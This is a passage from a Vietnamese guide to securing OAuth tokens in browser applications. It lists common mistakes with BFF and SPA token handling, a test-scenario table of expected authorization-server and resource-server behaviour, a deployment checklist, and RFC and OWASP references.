### Lỗi 5 — Dùng cookie mà bỏ CSRF

Browser có thể tự gửi cookie. SameSite hữu ích nhưng không phải phòng tuyến duy nhất. BFF cần CSRF/Origin protections.

### Lỗi 6 — Coi CORS là xác thực API

CORS chỉ là cơ chế browser. RS vẫn phải xác minh token, audience, scope và quyền trên dữ liệu.

### Lỗi 7 — Đưa Bearer token vào URL để tránh preflight

URL có thể bị ghi vào history/log/telemetry. Không đổi kênh truyền credential để né chính sách trình duyệt.

### Lỗi 8 — Refresh token không có replay protection

Public client cần cơ chế bảo vệ refresh token theo AS/BCP. Nhiều tab dùng lại RT cũ có thể gây lỗi reuse; phải điều phối và xử lý đúng.

### Lỗi 9 — Cho browser gọi BFF như open proxy

BFF tự thêm token vào URL bất kỳ có thể làm token rò rỉ sang domain của attacker. Chỉ cho route/destination cố định được đăng ký.

### Lỗi 10 — Logout chỉ xóa token trong UI

Token bị đánh cắp có thể vẫn active. Phải có chính sách revoke, vô hiệu hóa session và theo dõi độ trễ RS nhận trạng thái.

### Lỗi 11 — Chỉ kiểm tra token có mặt

Một chuỗi bất kỳ hoặc token dành cho API khác không thể được chấp nhận. Opaque token cần introspection/lookup đáng tin, sau đó scope/audience/object authorization.

### Lỗi 12 — AS lỗi thì cho phép request

Introspection timeout không phải `active: true`. Cache quá hạn không đủ chứng cứ; fail closed và trả lỗi dịch vụ phù hợp.

## 16. Bảng kiểm thử từ browser đến Resource Server

| Kịch bản | Kết quả mong đợi |
| --- | --- |
| SPA Authorization Code + PKCE với verifier đúng | AS cấp token theo grant/policy |
| Code đổi bằng verifier sai | AS từ chối |
| OAuth callback có `state` sai | Browser/BFF từ chối |
| Redirect URI không hợp lệ | AS từ chối |
| SPA bundle chứa client secret | Security check phát hiện, không phát hành |
| XSS chạy khi access token ở localStorage | Threat model phát hiện khả năng đọc credential |
| Memory-only access token qua reload | Token không tồn tại bền; flow khôi phục hợp lệ |
| XSS trong BFF app cố đọc HttpOnly cookie | JS không đọc được cookie trực tiếp |
| XSS trong BFF app cố gọi API bằng cookie | Chính sách vẫn giới hạn tác vụ; không coi HttpOnly là chống XSS hoàn toàn |
| Session cookie BFF thiếu `HttpOnly`/`Secure` | Kiểm thử cấu hình phát hiện |
| `__Host-` cookie có `Domain` | Cấu hình không hợp lệ theo prefix |
| POST thay đổi dữ liệu qua BFF không có CSRF evidence | Từ chối |
| SPA gửi Authorization header cross-origin | CORS và token validation đều hoạt động đúng |
| CORS cho phép origin nhưng token sai audience | RS vẫn từ chối |
| Token nằm trong query URL hoặc frontend error log | Kiểm tra phát hiện và loại bỏ |
| Opaque token active, đúng audience/scope và quyền order | RS cho phép đúng dữ liệu |
| Token active nhưng scope thiếu | RS từ chối 403 |
| Token active nhưng audience Billing gửi Orders | RS từ chối |
| Token đúng aud/scope nhưng sai owner/tenant | RS từ chối dữ liệu |
| AS trả HTTP 200 và `active: false` | RS từ chối |
| AS timeout, cache đã hết hạn | RS không cấp quyền, trả lỗi dependency |
| AS timeout, cache còn hạn đúng ngữ cảnh | Chỉ dùng theo policy và vẫn kiểm tra quyền |
| Refresh token RT1 bị dùng lại sau RT2 | AS/client xử lý reuse đúng cơ chế được triển khai |
| Hai tab refresh đồng thời | Không retry vô hạn, race được quản lý |
| DPoP-bound token thiếu proof | RS từ chối nếu yêu cầu sender constraint |
| BFF nhận URL proxy tùy ý ngoài allowlist | BFF từ chối |
| Browser cố giả mạo `X-Verified-User` | Backend không tin header tự khai |
| Logout vô hiệu hóa BFF session | Session cũ không còn truy cập được |
| Token vừa revoke nhưng RS cache active | Đo SLO revoke → RS deny |
| API trả 503 khi AS outage | Frontend không xử lý như invalid token chắc chắn |

Ngoài pass/fail, giám sát tỉ lệ 401/403/503, refresh loops, token exfiltration indicators, CORS errors, cache hit/miss, p95/p99 introspection latency và thời gian thu hồi token có hiệu lực.

## 17. Checklist triển khai bảo mật

1. **Chọn kiến trúc giữ token:** nếu có backend đáng tin, đánh giá BFF trước khi đưa token vào JavaScript.
2. **Phân biệt Bearer với opaque/JWT:** opaque không miễn trừ bảo vệ credential.
3. **Dùng Authorization Code + PKCE S256:** kiểm tra state, redirect URI, issuer/transaction; không dùng implicit cho ứng dụng mới.
4. **Không gửi client secret tới browser** hoặc viết token trong bundle/HTML.
5. **BFF:** OAuth token ở server, session ID ngẫu nhiên trong HttpOnly/Secure/SameSite cookie, CSRF protection và server-side logout.
6. **SPA giữ token:** giảm thời hạn và lưu bền, kiểm soát XSS/supply chain/CSP/Trusted Types, hiểu memory không chống XSS tuyệt đối.
7. **Không đưa Bearer token vào URL, analytics, console hoặc error logs.**
8. **CORS đúng origin/method/header**, nhưng vẫn bắt buộc token validation ở RS.
9. **Refresh token:** replay protection, rotation/concurrency policy, lifetime và revocation đúng AS.
10. **Xác minh opaque token:** `active`, audience, scope, exp, sender constraint và quyền tài nguyên.
11. **Chống BOLA:** tenant, owner, ACL, list/search/export và field-level authorization.
12. **Cache có hạn:** TTL không vượt `exp`; ràng buộc issuer/context, đo revoke latency.
13. **Fail closed khi AS/introspection/permission store lỗi**; không dùng cache đã hết hạn.
14. **Ngăn BFF open proxy:** allowlist destination/route, không gửi credential sang host tùy ý.
15. **Logout là quy trình nhiều lớp:** session invalidation, xóa cookie, AS token/grant revocation khi cần.
16. **Kiểm thử threat model:** XSS, CSRF, token leak, refresh reuse, AS outage, gateway bypass và sai audience.

**Kết luận:** Token trong browser là một lựa chọn có hệ quả trực tiếp tới bảo mật. **Bearer opaque access token** vẫn là credential có thể bị sử dụng khi bị lộ, dù nội dung của nó không thể đọc thành claims. **BFF** giúp giữ OAuth token ngoài JavaScript, còn **SPA trực tiếp giữ token** cần phòng XSS, dùng PKCE và thiết kế lưu trữ/refresh rõ ràng. Trong mọi trường hợp, **Resource Server phải xác minh token đang active, đúng audience, đủ scope, còn hạn và có quyền trên tài nguyên cụ thể**, kể cả khi browser, gateway hoặc BFF đã thực hiện một phần kiểm tra trước đó.

### Tài liệu chuẩn tham khảo

- **RFC 6749 — The OAuth 2.0 Authorization Framework:** public/confidential client, authorization grant và access token.
- **RFC 6750 — OAuth 2.0 Bearer Token Usage:** Bearer header, `invalid_token` và `insufficient_scope`.
- **RFC 7636 — Proof Key for Code Exchange (PKCE):** `code_verifier` và `code_challenge`.
- **RFC 7662 — OAuth 2.0 Token Introspection:** `active`, `scope`, `aud` và trạng thái opaque token.
- **RFC 7009 — OAuth 2.0 Token Revocation:** access/refresh token revocation.
- **RFC 8707 — Resource Indicators for OAuth 2.0:** token theo resource/audience đích.
- **RFC 9449 — OAuth 2.0 Demonstrating Proof of Possession (DPoP):** sender-constrained access token.
- **RFC 9700 — Best Current Practice for OAuth 2.0 Security:** khuyến nghị bảo mật OAuth và refresh token cho public client.
- **OWASP Cross Site Scripting Prevention Cheat Sheet:** phòng ngừa XSS.
- **OWASP Cross-Site Request Forgery Prevention Cheat Sheet:** các biện pháp bảo vệ CSRF.
